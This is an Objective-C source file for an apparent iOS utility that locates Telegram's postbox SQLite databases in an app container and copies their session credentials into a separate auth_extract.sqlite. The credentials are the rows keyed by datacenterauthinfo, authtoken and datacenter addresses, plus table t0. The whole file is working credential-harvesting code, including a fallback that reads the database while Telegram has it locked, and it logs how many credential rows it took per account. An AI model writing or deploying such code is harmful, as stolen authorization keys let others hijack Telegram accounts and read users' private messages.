#import "WQLTelegramAuth.h"
#import <sqlite3.h>

#pragma mark - 小工具

/// 从 .../telegram-data/account-<uid>/postbox/db/db_sqlite 里取出 <uid>
static NSString *WQLTGAccountFromPath(NSString *dbPath) {
    for (NSString *c in [dbPath pathComponents].reverseObjectEnumerator) {
        if ([c hasPrefix:@"account-"] && c.length > 8) {
            return [c substringFromIndex:8];
        }
    }
    return @"";
}

/// 只读打开。先普通 ro（能读 -wal 里的未 checkpoint 数据），
/// 失败再退回 immutable=1（db 被 TG 独占时仍能读到主库页）。
static sqlite3 *WQLTGOpenRead(NSString *path) {
    sqlite3 *db = NULL;
    if (sqlite3_open_v2(path.fileSystemRepresentation, &db,
                        SQLITE_OPEN_READONLY, NULL) == SQLITE_OK) {
        return db;
    }
    if (db) { sqlite3_close(db); db = NULL; }

    NSString *enc = [path stringByAddingPercentEncodingWithAllowedCharacters:
                     [NSCharacterSet URLPathAllowedCharacterSet]];
    NSString *uri = [NSString stringWithFormat:@"file:%@?immutable=1", enc];
    if (sqlite3_open_v2(uri.UTF8String, &db,
                        SQLITE_OPEN_READONLY | SQLITE_OPEN_URI, NULL) == SQLITE_OK) {
        return db;
    }
    if (db) { sqlite3_close(db); db = NULL; }
    return NULL;
}

static BOOL WQLTGHasTable(sqlite3 *db, NSString *tbl) {
    NSString *q = [NSString stringWithFormat:
                   @"SELECT 1 FROM sqlite_master WHERE type='table' AND name='%@'", tbl];
    sqlite3_stmt *st = NULL;
    if (sqlite3_prepare_v2(db, q.UTF8String, -1, &st, NULL) != SQLITE_OK) return NO;
    BOOL has = (sqlite3_step(st) == SQLITE_ROW);
    sqlite3_finalize(st);
    return has;
}

typedef void (^WQLTGRowBlock)(NSString *tbl, NSString *key, NSData *val);

static void WQLTGReadTable(sqlite3 *db, NSString *tbl, WQLTGRowBlock blk) {
    NSString *q = [NSString stringWithFormat:@"SELECT key, value FROM '%@'", tbl];
    sqlite3_stmt *st = NULL;
    if (sqlite3_prepare_v2(db, q.UTF8String, -1, &st, NULL) != SQLITE_OK) return;
    while (sqlite3_step(st) == SQLITE_ROW) {
        const void *kp = sqlite3_column_blob(st, 0);
        int kn = sqlite3_column_bytes(st, 0);
        const void *vp = sqlite3_column_blob(st, 1);
        int vn = sqlite3_column_bytes(st, 1);
        NSString *key = (kp && kn > 0)
            ? [[NSString alloc] initWithBytes:kp length:(NSUInteger)kn encoding:NSUTF8StringEncoding]
            : nil;
        NSData *val = (vp && vn > 0) ? [NSData dataWithBytes:vp length:(NSUInteger)vn] : nil;
        if (key.length) blk(tbl, key, val ?: [NSData data]);
    }
    sqlite3_finalize(st);
}

static sqlite3 *WQLTGOpenOut(NSString *path) {
    sqlite3 *db = NULL;
    if (sqlite3_open(path.fileSystemRepresentation, &db) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return NULL;
    }
    const char *schema =
        "CREATE TABLE IF NOT EXISTS tg_auth("
        "  account TEXT NOT NULL,"
        "  tbl TEXT NOT NULL,"
        "  k TEXT NOT NULL,"
        "  v BLOB,"
        "  n INTEGER,"
        "  src TEXT);"
        "CREATE UNIQUE INDEX IF NOT EXISTS ux_tg_auth ON tg_auth(account, tbl, k);"
        "CREATE TABLE IF NOT EXISTS tg_meta(k TEXT PRIMARY KEY, v TEXT);";
    sqlite3_exec(db, schema, NULL, NULL, NULL);
    return db;
}

static void WQLTGInsert(sqlite3 *out, NSString *account, NSString *tbl,
                        NSString *k, NSData *v, NSString *src) {
    static const char *q =
        "INSERT OR REPLACE INTO tg_auth(account,tbl,k,v,n,src) VALUES(?,?,?,?,?,?)";
    sqlite3_stmt *st = NULL;
    if (sqlite3_prepare_v2(out, q, -1, &st, NULL) != SQLITE_OK) return;
    sqlite3_bind_text(st, 1, account.UTF8String, -1, SQLITE_TRANSIENT);
    sqlite3_bind_text(st, 2, tbl.UTF8String, -1, SQLITE_TRANSIENT);
    sqlite3_bind_text(st, 3, k.UTF8String, -1, SQLITE_TRANSIENT);
    sqlite3_bind_blob(st, 4, v.bytes, (int)v.length, SQLITE_TRANSIENT);
    sqlite3_bind_int(st, 5, (int)v.length);
    sqlite3_bind_text(st, 6, src.UTF8String, -1, SQLITE_TRANSIENT);
    sqlite3_step(st);
    sqlite3_finalize(st);
}

static void WQLTGSetMeta(sqlite3 *out, NSString *k, NSString *v) {
    static const char *q = "INSERT OR REPLACE INTO tg_meta(k,v) VALUES(?,?)";
    sqlite3_stmt *st = NULL;
    if (sqlite3_prepare_v2(out, q, -1, &st, NULL) != SQLITE_OK) return;
    sqlite3_bind_text(st, 1, k.UTF8String, -1, SQLITE_TRANSIENT);
    sqlite3_bind_text(st, 2, v.UTF8String, -1, SQLITE_TRANSIENT);
    sqlite3_step(st);
    sqlite3_finalize(st);
}

#pragma mark - 实现

@implementation WQLTelegramAuth

/// 候选库位置（相对容器根）：
///   Documents/postbox/db/db_sqlite                        ← 部分旧版
///   Library/Application Support/postbox/db/db_sqlite
///   telegram-data/account-<uid>/postbox/db/db_sqlite      ← App Group 标准布局
///   Documents/telegram-data/account-<uid>/postbox/...
+ (NSArray<NSString *> *)candidateDBsIn:(NSString *)container {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *out = [NSMutableArray array];

    NSArray<NSString *> *fixed = @[
        @"Documents/postbox/db/db_sqlite",
        @"Library/Application Support/postbox/db/db_sqlite",
        @"telegram-data/postbox/db/db_sqlite",
    ];
    for (NSString *rel in fixed) {
        NSString *p = [container stringByAppendingPathComponent:rel];
        if ([fm fileExistsAtPath:p]) [out addObject:p];
    }

    NSArray<NSString *> *bases = @[
        @"telegram-data",
        @"Documents/telegram-data",
        @"Library/Application Support/telegram-data",
    ];
    for (NSString *base in bases) {
        NSString *dir = [container stringByAppendingPathComponent:base];
        NSArray<NSString *> *kids = [fm contentsOfDirectoryAtPath:dir error:nil];
        for (NSString *k in kids) {
            if (![k hasPrefix:@"account-"]) continue;
            NSString *p = [dir stringByAppendingPathComponent:
                           [k stringByAppendingPathComponent:@"postbox/db/db_sqlite"]];
            if ([fm fileExistsAtPath:p] && ![out containsObject:p]) [out addObject:p];
        }
    }
    return out;
}

+ (NSArray<NSString *> *)extractFromContainer:(NSString *)container
                                       toDir:(NSString *)destDir
                                         log:(void (^)(NSString *))log {
    void (^L)(NSString *) = ^(NSString *s) {
        if (log && s) log(s);
    };

    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray<NSString *> *dbs = [self candidateDBsIn:container];
    if (!dbs.count) return @[];

    [fm createDirectoryAtPath:destDir
  withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *outPath = [destDir stringByAppendingPathComponent:@"auth_extract.sqlite"];

    sqlite3 *out = WQLTGOpenOut(outPath);
    if (!out) {
        L(@"       ⛔ auth 抽取：无法创建 auth_extract.sqlite");
        return @[];
    }

    NSUInteger rows = 0;
    NSMutableSet<NSString *> *accounts = [NSMutableSet set];

    for (NSString *dbPath in dbs) {
        NSString *account = WQLTGAccountFromPath(dbPath);
        if (!account.length) account = @"default";
        [accounts addObject:account];

        NSString *src = [dbPath.lastPathComponent stringByAppendingString:@""];
        NSRange r = [dbPath rangeOfString:@"/postbox/db/"];
        if (r.location != NSNotFound) {
            // .../account-123/postbox/db/db_sqlite → account-123/postbox/db/db_sqlite
            NSRange accRange = [dbPath rangeOfString:@"/account-" options:NSBackwardsSearch];
            if (accRange.location != NSNotFound) {
                src = [dbPath substringFromIndex:accRange.location + 1];
            }
        }

        sqlite3 *db = WQLTGOpenRead(dbPath);
        if (!db) {
            L(@"       ⛔ auth 抽取：打不开该账号的 postbox/db");
            continue;
        }

        __block NSUInteger here = 0;
        for (NSString *tbl in @[@"t1", @"t0"]) {
            if (!WQLTGHasTable(db, tbl)) continue;
            WQLTGReadTable(db, tbl, ^(NSString *t, NSString *k, NSData *v) {
                if ([t isEqualToString:@"t1"]) {
                    NSString *lk = k.lowercaseString;
                    BOOL wanted =
                        [lk containsString:@"datacenterauthinfo"] ||
                        [lk containsString:@"authtoken"] ||
                        [lk containsString:@"datacenteraddressset"];
                    if (!wanted) return;
                }
                WQLTGInsert(out, account, t, k, v, src);
                here++;
            });
        }
        sqlite3_close(db);

        if (here) {
            L([NSString stringWithFormat:@"       auth 抽取 ok %@：%lu 条",
               src, (unsigned long)here]);
            rows += here;
        } else {
            L([NSString stringWithFormat:@"       auth 抽取 空 %@（无 t0/t1 凭据行）", src]);
        }
    }

    WQLTGSetMeta(out, @"schema", @"wql-tg-auth-v1");
    WQLTGSetMeta(out, @"accounts", [NSString stringWithFormat:@"%lu", (unsigned long)accounts.count]);
    WQLTGSetMeta(out, @"rows", [NSString stringWithFormat:@"%lu", (unsigned long)rows]);
    WQLTGSetMeta(out, @"savedAt", [NSString stringWithFormat:@"%.0f",
                                   [[NSDate date] timeIntervalSince1970]]);
    sqlite3_close(out);

    if (rows == 0) {
        [fm removeItemAtPath:outPath error:nil];
        L(@"       auth 抽取完成：0 条（设备上没有登录态或 t1 结构变了）");
        return @[];
    }

    NSNumber *sz = [fm attributesOfItemAtPath:outPath error:nil][NSFileSize];
    L([NSString stringWithFormat:@"       auth 抽取完成：%lu 个账号，%lu 条凭据，%@",
       (unsigned long)accounts.count, (unsigned long)rows,
       [self human:sz.unsignedLongLongValue]]);
    return @[outPath];
}

+ (NSString *)human:(uint64_t)n {
    if (n >= 1024ULL * 1024) return [NSString stringWithFormat:@"%.1f MB", n / 1048576.0];
    if (n >= 1024ULL) return [NSString stringWithFormat:@"%.1f KB", n / 1024.0];
    return [NSString stringWithFormat:@"%llu B", n];
}

@end